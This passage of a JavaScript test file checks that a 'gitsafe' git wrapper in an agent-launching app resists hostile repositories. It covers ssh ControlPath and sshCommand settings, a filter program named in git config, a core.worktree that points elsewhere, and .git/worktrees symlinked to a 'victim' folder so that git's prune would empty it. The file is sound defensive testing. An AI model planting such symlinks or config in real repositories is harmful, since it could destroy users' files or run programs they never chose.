    // A ControlPath no pattern can say (in your home itself), ControlMaster auto: your own ssh command.
    write(path.join(H, '.ssh', 'config'), 'Host *\n  ControlMaster auto\n  ControlPath ~/.ssh_mux_%h_%p_%r\n')
    fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, `${had}[core]\n\tsshCommand = ${path.join(B, 'ssh')}\n`)
    fresh()
    const a = await withEnv({ HOME: H }, () => gitsafe.git(P, ['fetch', '--quiet', '--end-of-options', 'origin'], { net: true, timeout: 30000 }))
    ok(a.ok && fetched() && /-o ControlMaster=no/.test(said()), 'a ControlPath it can\'t allow, your own ssh command: the fetch goes through, with ControlMaster=no', { a, said: said() })
    // The same with no ssh command of yours: ssh as PATH finds it.
    fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, had)
    fresh()
    const b = await withEnv({ HOME: H, PATH: `${B}${path.delimiter}${process.env.PATH}` }, () => gitsafe.git(P, ['fetch', '--quiet', '--end-of-options', 'origin'], { net: true, timeout: 30000 }))
    ok(b.ok && fetched() && /-o ControlMaster=no/.test(said()), 'and with none: ssh as PATH finds it, the same', { b, said: said() })
    // A connection you have open already (its socket where your ControlPath says): used.
    write(path.join(H, '.ssh', 'config'), 'Host *\n  ControlMaster auto\n  ControlPath ~/.ssh/cm-%h\n')
    const { createServer } = await import('node:net')
    const master = { n: 0 }
    master.server = createServer((c) => { master.n++; c.destroy() })
    const was = process.cwd()
    process.chdir(path.join(H, '.ssh'))
    try { master.server.listen('cm-fakehost') } finally { process.chdir(was) }
    await new Promise((res) => master.server.once('listening', res))
    fresh()
    const c = await withEnv({ HOME: H, PATH: `${B}${path.delimiter}${process.env.PATH}` }, () => gitsafe.git(P, ['fetch', '--quiet', '--end-of-options', 'origin'], { net: true, timeout: 30000 }))
    master.server.close()
    ok(c.ok && fetched() && master.n > 0, 'a connection you have open (its socket there): ssh still reaches it', { c, conns: master.n, said: said() })
  } finally {
    fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, had)
  }
})

await part('a worktrees folder that\'s a link to another folder of yours (worktree prune)', async () => {
  if (IS_WIN) return ok(true, 'links to folders: not on Windows')
  // git's own prune empties what .git/worktrees, or a worktree's own folder in it, links to.
  const victim = (n) => { const v = path.join(U, n); fs.rmSync(v, { recursive: true, force: true }); write(path.join(v, 'photos', 'p.jpg'), 'p\n'); write(path.join(v, 'notes.txt'), 'n\n'); return v }
  const left = (v) => ['photos/p.jpg', 'notes.txt'].every((f) => fs.existsSync(path.join(v, f)))
  const ls = (d) => { try { return fs.readdirSync(d) } catch { return null } }
  const r = repo(path.join(U, 'prune-link'), { attributes: false })
  const v1 = victim('prune-victim-1')
  fs.symlinkSync(v1, path.join(r, '.git', 'worktrees'))
  const p1 = await gitsafe.git(r, ['worktree', 'prune'])
  ok(left(v1), 'a worktrees folder that links to another folder: nothing in it taken away', { p1, left: ls(v1) })
  const t1 = await botchanges.prepare({ repo: r, dir: path.join(U, 'prune-link-bot'), branch: 'bot/link/1' }).then(() => null, (e) => e.message)
  ok(/links? to another folder/.test(t1 || '') && left(v1), 'a bot\'s copy there: none, saying why, and nothing taken away', t1)
  fs.unlinkSync(path.join(r, '.git', 'worktrees'))
  // A worktree of its own, gone, beside one whose own folder links elsewhere.
  const r2 = repo(path.join(U, 'prune-entry'), { attributes: false })
  gitIn(r2, 'worktree', 'add', '-q', '--detach', path.join(U, 'prune-entry-wt'), 'HEAD')
  fs.rmSync(path.join(U, 'prune-entry-wt'), { recursive: true, force: true })
  const v2 = victim('prune-victim-2')
  fs.symlinkSync(v2, path.join(r2, '.git', 'worktrees', 'evil'))
  const p2 = await gitsafe.git(r2, ['worktree', 'prune'])
  ok(p2.ok && left(v2) && !fs.existsSync(path.join(r2, '.git', 'worktrees', 'prune-entry-wt')), 'a worktree whose folder is gone: forgotten; one whose own folder links elsewhere: nothing in it taken away', { p2, left: ls(v2), worktrees: ls(path.join(r2, '.git', 'worktrees')) })
})

// ---------- The app: Changes ----------
const kit = await startKit('git-safe', {})
try {
  kit.program('claude', fs.readFileSync(path.join(TEST, 'stand-ins', 'claude.cjs'), 'utf8'))
  await kit.api('/setup', { name: 'Tester' })
  await kit.api('/agents/catalog')
  const M = path.join(kit.home, 'ran')
  const shop = hostile(repo(path.join(kit.home, 'code', 'shop')), M)
  work(shop)
  const away = hostile(repo(path.join(kit.home, 'code', 'away')), M)
  fs.mkdirSync(path.join(kit.home, 'code', 'elsewhere'), { recursive: true })
  gitIn(away, 'config', 'core.worktree', slash(path.join(kit.home, 'code', 'elsewhere')))
  const launch = async (cwd, label) => (await kit.api('/agents/launch', { kind: 'claude', cwd, label, newSpace: label, prompt: 'idle' })).paneId
  const shopPane = await launch(shop, 'Shop')
  const awayPane = await launch(away, 'Away')
  ok(!!shopPane && !!awayPane, 'two agents, in the two repositories (the stand-in Claude Code)')
  const enc = encodeURIComponent
  const g = await kit.api(`/agents/${enc(shopPane)}/git`)
  ok(g.repo && g.files.some((f) => f.path === 'notes.md') && g.filters?.join() === 'x', 'its Changes, from the server: the changes, and the filter it doesn\'t run', g)
  const ga = await kit.api(`/agents/${enc(awayPane)}/git`)
  ok(ga.repo === false && ga.skipped === 'elsewhere', 'the other\'s: not read, and why', ga)

  const { b, which } = await browser()
  const tag = which === 'webkit' ? 'webkit-' : ''
  for (const look of [{ mode: 'light', theme: 'sky' }, { mode: 'dark', theme: 'midnight' }]) {
    for (const phone of [false, true]) {
      const t = `${look.mode}${phone ? ' phone' : ''}`
      const { ctx, p, errors } = await page(b, kit.url, { ...look, phone })
      // (Open until its console shows: its message box.)
      const open = (pane) => until(() => p.evaluate((id) => { window.dispatchEvent(new CustomEvent('bridge-open-agent', { detail: { paneId: id } })); return !!document.querySelector(`textarea[data-composer="${CSS.escape(id)}"]`) }, pane), 20000)
      await open(shopPane)
      ok(await showView(p, shopPane, 'changes'), `${t}: Changes opens`)
      const note = p.locator('.changes-note')
      const rows = await until(async () => { const n = await p.locator('.chg-row').allInnerTexts(); return n.some((x) => /notes\.md/.test(x)) && n }, 15000)
      ok(!!rows && rows.some((x) => /new\.txt/.test(x)), `${t}: its changes listed`, rows)
      ok(/Some changed files go through a program this repository's git settings name \(x\)\. Bridge AI doesn't run it/.test(await note.innerText().catch(() => '')), `${t}: a line says a.txt goes through a program it doesn't run`, await note.innerText().catch(() => ''))
      await shot(p, `${tag}git-safe-changes-${look.mode}${phone ? '-phone' : ''}`)
      await open(awayPane)
      ok(await showView(p, awayPane, 'changes'), `${t}: the other's Changes opens`)
      const said = p.locator('.changes-skipped')
      ok(await said.waitFor({ timeout: 15000 }).then(() => true, () => false) && /Bridge AI didn't read the changes here: this repository's git settings keep its files in another folder\. Run git status in a terminal to see them\./.test(await said.innerText()), `${t}: one line says its changes weren't read, and why`, await said.innerText().catch(() => ''))
      ok(!/isn't a git repository|No uncommitted changes/.test(await p.locator('section.console').last().innerText().catch(() => '')), `${t}: never as no changes or no repository`)
      await shot(p, `${tag}git-safe-skipped-${look.mode}${phone ? '-phone' : ''}`)
      ok(!errors.length, `${t}: no page errors`, errors)
      await ctx.close()
    }
  }
  await b.close()
  ok(!kinds(M).length, 'the app: nothing either repository\'s settings name ran', kinds(M))
} catch (e) {
  ok(false, `crashed: ${e.stack}`)
} finally {
  if (process.env.BRIDGE_TEST_KEEP_LOG) console.log(kit.log().slice(-4000))
  kit.stop()
}
process.exit(done().fail ? 1 : 0)
